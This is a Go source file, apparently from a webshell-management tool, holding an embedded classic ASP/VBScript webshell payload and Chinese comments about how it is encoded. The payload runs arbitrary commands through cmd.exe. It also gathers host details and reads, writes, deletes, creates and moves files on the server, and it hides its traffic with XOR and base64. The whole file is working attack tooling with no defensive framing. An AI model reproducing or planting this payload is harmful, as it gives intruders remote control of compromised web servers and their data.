package payload

// ASP（VBScript）载荷源码。
//
// 经典 ASP 马（shell.asp）把请求体逐字节异或后直接 `execute`，所以这里同样是
// 「源码型载荷」：参数以 base64 内嵌，整段脚本只用 ASCII 字符（中文路径都在
// base64 里），避免 execute 时的代码页问题。
//
// VBScript 没有字节数组字面量，二进制一律走 ADODB.Stream + MSXML base64：
//
//	BhStr2Bin / BhBin2Str  文本（UTF-8）与字节流互转
//	BhB64Raw               字节 → base64（响应 msg 用）
//	BhB64Bin               base64 → 字节（写文件用）
//
// 响应体是 XOR(base64(utf8 文本))，纯 ASCII，能安全 BinaryWrite。
const aspShell = `Function BhB64Bin(s)
  Dim ox, nd
  Set ox = CreateObject("MSXML2.DOMDocument")
  Set nd = ox.createElement("base64")
  nd.dataType = "bin.base64"
  nd.text = s
  BhB64Bin = nd.nodeTypedValue
End Function
Function BhBin2Str(b)
  Dim st
  Set st = CreateObject("ADODB.Stream")
  st.Type = 1
  st.Open
  st.Write b
  st.Position = 0
  st.Type = 2
  st.Charset = "utf-8"
  st.Position = 0
  BhBin2Str = st.ReadText
  st.Close
End Function
Function BhStr2Bin(s)
  Dim st, b, head
  Set st = CreateObject("ADODB.Stream")
  st.Type = 2
  st.Charset = "utf-8"
  st.Open
  st.WriteText s
  st.Position = 0
  st.Type = 1
  st.Position = 0
  ' ADODB.Stream 写 UTF-8 文本会带 BOM：读走前 3 字节再回退指针，
  ' 这样拿到的仍是「字节数组」（用 MidB 切会退化成字符串，MSXML 就没法编 base64 了）
  head = st.Read(1)
  If VarType(head) >= 8192 Then
    If Len(head) > 0 Then
      If AscB(MidB(head, 1, 1)) = 239 Then st.Position = 3 Else st.Position = 0
    Else
      st.Position = 0
    End If
  Else
    st.Position = 0
  End If
  b = st.Read
  st.Close
  BhStr2Bin = b
End Function
Function BhB64Raw(b)
  Dim ox, nd, t
  Set ox = CreateObject("MSXML2.DOMDocument")
  Set nd = ox.createElement("base64")
  nd.dataType = "bin.base64"
  nd.nodeTypedValue = b
  t = nd.text
  ' MSXML 的 bin.base64 输出带 "77u/" 前缀（表示 base64 变体），要去掉
  If Mid(t, 1, 4) = "77u/" Then t = Mid(t, 5)
  BhB64Raw = Replace(Replace(t, vbCr, ""), vbLf, "")
End Function
Function BhB64Txt(s)
  BhB64Txt = BhB64Raw(BhStr2Bin(s))
End Function
Function BhB64Dec(s)
  BhB64Dec = BhBin2Str(BhB64Bin(s))
End Function
Function BhXor(s, k)
  Dim i, o, b, buf, n
  o = ""
  buf = ""
  n = Len(s)
  For i = 1 To n
    b = Asc(Mid(s, i, 1))
    buf = buf & Chr(b Xor Asc(Mid(k, ((i) And 15) + 1, 1)))
    If (i Mod 4096) = 0 Then
      o = o & buf
      buf = ""
    End If
  Next
  BhXor = o & buf
End Function
Function BhParsed(s)
  Dim d, lines, i, ln, pos
  Set d = CreateObject("Scripting.Dictionary")
  lines = Split(s, vbLf)
  For i = 0 To UBound(lines)
    ln = lines(i)
    If Len(ln) > 0 Then
      pos = InStr(ln, ":")
      If pos > 0 Then d(Left(ln, pos - 1)) = BhB64Dec(Mid(ln, pos + 1))
    End If
  Next
  Set BhParsed = d
End Function
Function BhMsgB64(m)
  If VarType(m) >= 8192 Then
    BhMsgB64 = BhB64Raw(m)
  ElseIf IsEmpty(m) Then
    BhMsgB64 = ""
  Else
    BhMsgB64 = BhB64Txt(CStr(m))
  End If
End Function
Sub BhRet(st, msg)
  Response.BinaryWrite BhStr2Bin(BhXor(BhB64Txt("status:" & BhB64Txt(st) & vbLf & "msg:" & BhMsgB64(msg)), BhK))
End Sub
Function BhFmt(d)
  BhFmt = Year(d) & "-" & Right("0" & Month(d), 2) & "-" & Right("0" & Day(d), 2) & " " & Right("0" & Hour(d), 2) & ":" & Right("0" & Minute(d), 2) & ":" & Right("0" & Second(d), 2)
End Function
Function BhAttr(isDir)
  If isDir Then BhAttr = "drwxr-xr-x" Else BhAttr = "-rw-r--r--"
End Function

Function BhUser()
  ' 经典 ASP 的运行账户交给上层用 whoami 补（%USERNAME% 拿到的是机器名，不准）
  BhUser = ""
End Function

Dim BhK, BhP, BhAct, BhPath
BhK = "" & Session("k")
If BhK = "" Then BhK = "__KEY__"
Set BhP = BhParsed(BhB64Dec("__PARAMS__"))
BhAct = ""
BhPath = ""
If BhP.Exists("act") Then BhAct = BhP("act")
If BhP.Exists("path") Then BhPath = BhP("path")

Dim fso, sh, st, ox, nd, out, d, f, sub2, ent
Set fso = CreateObject("Scripting.FileSystemObject")

If BhAct = "info" Then
  out = "OsInfo:" & BhB64Txt("Windows") & vbLf
  out = out & "ProcessArch:" & BhB64Txt("32") & vbLf
  out = out & "CurrentUser:" & BhB64Txt("") & vbLf
  out = out & "CurrentDir:" & BhB64Txt(Server.MapPath(".")) & vbLf
  out = out & "FileRoot:" & BhB64Txt(Server.MapPath("/")) & vbLf
  out = out & "LocalIp:" & BhB64Txt(Request.ServerVariables("LOCAL_ADDR")) & vbLf
  out = out & "ServerSoftware:" & BhB64Txt(Request.ServerVariables("SERVER_SOFTWARE")) & vbLf
  out = out & "Hostname:" & BhB64Txt(Request.ServerVariables("COMPUTERNAME"))
  BhRet "success", out
ElseIf BhAct = "cmd" Then
  On Error Resume Next
  Set sh = CreateObject("WScript.Shell")
  Dim ex, so, se2, cmdline
  cmdline = BhP("cmd")
  Set ex = sh.Exec("cmd.exe /c " & cmdline)
  Do While ex.Status = 0
    so = so & ex.StdOut.ReadAll
    se2 = se2 & ex.StdErr.ReadAll
  Loop
  so = so & ex.StdOut.ReadAll
  se2 = se2 & ex.StdErr.ReadAll
  If Err.Number <> 0 Then
    BhRet "fail", "command failed: " & Err.Description
  Else
    BhRet "success", so & se2
  End If
  On Error GoTo 0
ElseIf BhAct = "ls" Then
  If BhPath = "" Then BhPath = Server.MapPath(".")
  On Error Resume Next
  If Not fso.FolderExists(BhPath) Then
    BhRet "fail", "directory not found: " & BhPath
  Else
    Set d = fso.GetFolder(BhPath)
    out = ""
    For Each f In d.Files
      out = out & BhB64Txt(f.Name) & "|" & f.Size & "|0|" & BhB64Txt(BhFmt(f.DateLastModified)) & "|" & BhB64Txt(BhAttr(False)) & vbLf
    Next
    For Each sub2 In d.SubFolders
      out = out & BhB64Txt(sub2.Name) & "|0|1|" & BhB64Txt(BhFmt(sub2.DateLastModified)) & "|" & BhB64Txt(BhAttr(True)) & vbLf
    Next
    BhRet "success", out
  End If
  On Error GoTo 0
ElseIf BhAct = "size" Then
  On Error Resume Next
  If Not fso.FileExists(BhPath) Then
    BhRet "fail", "file not found: " & BhPath
  Else
    BhRet "success", CStr(fso.GetFile(BhPath).Size)
  End If
  On Error GoTo 0
ElseIf BhAct = "read" Then
  On Error Resume Next
  Dim off2, n2
  off2 = 0
  n2 = 0
  If BhP.Exists("off") Then off2 = CLng(BhP("off"))
  If BhP.Exists("n") Then n2 = CLng(BhP("n"))
  Set st = CreateObject("ADODB.Stream")
  st.Type = 1
  st.Open
  st.LoadFromFile BhPath
  st.Position = off2
  If n2 > 0 Then
    BhRet "success", st.Read(n2)
  Else
    BhRet "success", st.Read
  End If
  st.Close
  If Err.Number <> 0 Then BhRet "fail", "read failed: " & Err.Description
  On Error GoTo 0
ElseIf BhAct = "write" Then
  On Error Resume Next
  Dim off3, data3, tf
  off3 = 0
  If BhP.Exists("off") Then off3 = CLng(BhP("off"))
  data3 = BhB64Bin(BhP("data"))
  ' ADODB.Stream.SaveToFile 只能覆盖已存在的文件，所以先用 FSO 建一个空文件
  If Not fso.FileExists(BhPath) Then
    Set tf = fso.CreateTextFile(BhPath, True)
    tf.Close
  End If
  Set st = CreateObject("ADODB.Stream")
  st.Type = 1
  st.Open
  st.LoadFromFile BhPath
  st.Position = off3
  st.Write data3
  st.SaveToFile BhPath, 2
  st.Close
  If Err.Number <> 0 Then
    BhRet "fail", "write failed: " & Err.Description
  Else
    BhRet "success", CStr(fso.GetFile(BhPath).Size)
  End If
  On Error GoTo 0
ElseIf BhAct = "rm" Then
  On Error Resume Next
  If fso.FolderExists(BhPath) Then fso.DeleteFolder BhPath, True Else fso.DeleteFile BhPath, True
  If Err.Number <> 0 Then BhRet "fail", "delete failed: " & Err.Description Else BhRet "success", "ok"
  On Error GoTo 0
ElseIf BhAct = "mkdir" Then
  On Error Resume Next
  Dim parts, i2, cur
  parts = Split(Replace(BhPath, "/", "\"), "\")
  cur = ""
  For i2 = 0 To UBound(parts)
    If Len(parts(i2)) = 0 Then
      cur = "\"
    Else
      If Right(cur, 1) <> "\" And Len(cur) > 0 Then cur = cur & "\"
      cur = cur & parts(i2)
      If Not fso.FolderExists(cur) Then fso.CreateFolder cur
    End If
  Next
  If Err.Number <> 0 Then BhRet "fail", "mkdir failed: " & Err.Description Else BhRet "success", "ok"
  On Error GoTo 0
ElseIf BhAct = "mv" Then
  On Error Resume Next
  Dim to2
  to2 = BhP("to")
  If fso.FolderExists(BhPath) Then fso.MoveFolder BhPath, to2 Else fso.MoveFile BhPath, to2
  If Err.Number <> 0 Then BhRet "fail", "rename failed: " & Err.Description Else BhRet "success", "ok"
  On Error GoTo 0
Else
  BhRet "fail", "unknown action: " & BhAct
End If
`
